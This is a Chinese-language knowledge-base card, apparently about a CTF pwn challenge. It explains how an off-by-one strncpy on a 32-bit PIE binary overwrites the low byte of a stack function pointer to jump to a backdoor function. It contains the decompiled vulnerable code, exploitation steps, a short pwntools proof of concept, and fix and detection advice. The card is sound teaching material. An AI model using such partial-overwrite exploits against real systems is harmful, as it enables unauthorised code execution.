---
id: binary-pwn-stack-pie-strncpy-offbyone-function-pointer-lowbyte
title: PIE 下 strncpy 多拷 1 字节覆盖栈上函数指针最低字节：0x1F 字节拷进 0x1E 的 dest 越界到 v3，把 two 的低字节改成 0xD8 跳到同页后门函数
type: scenario
domain: binary
path: binary/pwn/stack
technique: pie-strncpy-offbyone-function-pointer-lowbyte-overwrite
tags:
- pwn
- stack-overflow
- pie
- partial-overwrite
- function-pointer
- strncpy
- off-by-one
- i386
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1354
  verified_at: '2026-12-17T09:31:27+08:00'
  notes: 已对照原文全文与 13 张图片核对：checksec 图（i386-32-little、Full RELRO、No canary、NX enabled、PIE enabled）；main 中 gets(&s) 后 select_func(&s)；select_func 中 dest [ebp-2Ah]、函数指针 v3 [ebp-Ch]、v3=two、strncpy(&dest,src,0x1F) 多拷 1 字节写到 v3 最低字节、strcmp(&dest,"one") 不成立则 return v3()；原文 exp "a"*0x1e+"\xd8" 与卡内 PoC 一致；保护/偏移/寄存器细节均与图片一致。无 CVE、无受影响版本；无 sources/source_url。
url: /docs/binary/pwn/stack/binary-pwn-stack-pie-strncpy-offbyone-function-pointer-lowbyte/
draft: false
kb_aliases:
- PIE 低位覆盖
- 函数指针低字节覆盖
- strncpy 0x1f 越界 1 字节
- 函数指针低位覆盖后门
- select_func v3 覆盖
- PIE partial overwrite 函数指针
---

## 一句话结论

32 位 PIE 程序（Full RELRO、NX、无 canary）的 `select_func(char *src)` 里 `char dest` 在 `[ebp-0x2Ah]`、函数指针 `int (*v3)(void)` 在 `[ebp-0xCh]`（相距 0x1E），`v3 = two; strncpy(&dest, src, 0x1Fu)` 多拷的 1 个字节正好写到 v3 的最低字节；main 用 gets 读入后传入，输入 `"a"*0x1E + "\xd8"` 在 strcmp(dest,"one") 不成立、v3 仍为 two 的前提下把它的最低字节改成 0xD8——因为 PIE 只随机化页以上地址、后门函数与 one/two 低 12 位固定且高 3 字节相同，`return v3()` 就直接跳进后门函数。

## 原理

- **程序逻辑**：`main` 里 `char s`（`[ebp-0x27h]`）→ `gets(&s)` → `select_func(&s)`；`select_func` 反编译为：
  ```c
  char dest;                    // [esp+Eh] [ebp-2Ah]
  int (*v3)(void);              // [esp+2Ch] [ebp-Ch]
  v3 = (int (*)(void))two;
  strncpy(&dest, src, 0x1Fu);
  if (!strcmp(&dest, "one")) v3 = (int (*)(void))one;
  return v3();
  ```
- **一字节越界**：dest 到 v3 为 0x2A-0xC = 0x1E 字节；`strncpy(..., 0x1F)` 正好多写 1 字节，落在 v3 最低字节（x86 小端指针首字节）。
- **PIE 下的部分覆盖**：PIE 只随机化页（低 12 位固定），同二进制内后门函数与 one/two 的高 3 字节相同、只需改最低字节；文中指出 one 的前 3 个字节与后门函数相同。输入 `"a"*0x1E + "\xd8"`：dest 为 0x1E 个 'a'（strcmp 不等于 "one"，不触发 v3=one 分支），v3 低字节被写成 0xD8 → `return v3()` 调到后门。
- **为什么成立**：程序员按“输入最长 0x1E”给 strncpy 写 0x1F，忽略了 dest 紧邻函数指针；同时 PIE 的页粒度随机化使低字节覆盖可以确定性命中同页函数（无需爆破）。
- **保护**：checksec 显示 i386-32-little、Full RELRO、No canary、NX enabled、PIE enabled。

## 触发条件

- 存在把用户输入 strncpy 进栈缓冲且长度比缓冲多 1 字节的代码，且缓冲后紧邻函数指针/可被间接调用的指针；
- PIE 开启但目标函数与合法函数在同一 256 字节区间（高 3 字节相同）；
- 程序在 strncpy 后会通过该函数指针调用（本例 return v3()）。

## 利用步骤

1. checksec：i386 PIE、NX、Full RELRO、无 canary；IDA 看 main 与 select_func。
2. 算 dest→v3 偏移：ebp-0x2A 到 ebp-0xC = 0x1E；strncpy 长度 0x1F 多 1 字节。
3. 确认目标后门函数（打印 flag/调用 system）地址最低字节（本例 0xD8），且与 one/two 高 3 字节相同。
4. 输入 `b"a"*0x1e + b"\xd8"`（不能含 NUL，否则 strncpy 会截断）、等程序回显 "Which function would you like to call?" 后发送。
5. 程序 `return v3()` 跳到后门函数，拿 flag / 执行命令。

## PoC

```python
from pwn import *
context.log_level = 'debug'
p = remote(host, port)   # 或 process('pwn2')
pay = b"a" * 0x1e + b"\xd8"
p.recvuntil("Which function would you like to call?")
p.sendline(pay)
p.interactive()
```

## 变体与关联

- PIE 下返回地址低 2 字节部分覆盖 + 1/16 爆破见 [[binary-pwn-stack-pie-partial-overwrite-low2-bytes-1-in-16-brute]]（本卡是函数指针低 1 字节、确定性命中同页函数，无需爆破）。
- 覆盖相邻函数指针（无 PIE、直接写完整地址）见 [[binary-pwn-stack-adjacent-function-pointer-overwrite-ret2win]]。
- 变体：若目标函数不在同页需多字节覆盖或爆破；溢出长度固定 1 字节时优先找同页/同 256 字节块内的目标（如后门、system@plt 邻近函数）。

## 检测与防御

- 修复：strncpy 长度用 `sizeof(dest)`（含结尾 NUL 的语义要算清），或改用 `strncpy(dest, src, sizeof(dest)-1); dest[sizeof(dest)-1]=0;`；开启 canary/PIE 全量随机化也挡不住低字节覆盖（同页内）。
- 检测：关注 strncpy/snprintf 长度比目标缓冲大 1 的 off-by-one；开 stack canary 可在溢出更长时拦截。
- 加固：Full RELRO + PIE + NX 是本题已有配置但不足以阻止本手法；函数指针应加 gcc `-fstack-protector` 与 `-fcf-protection`。
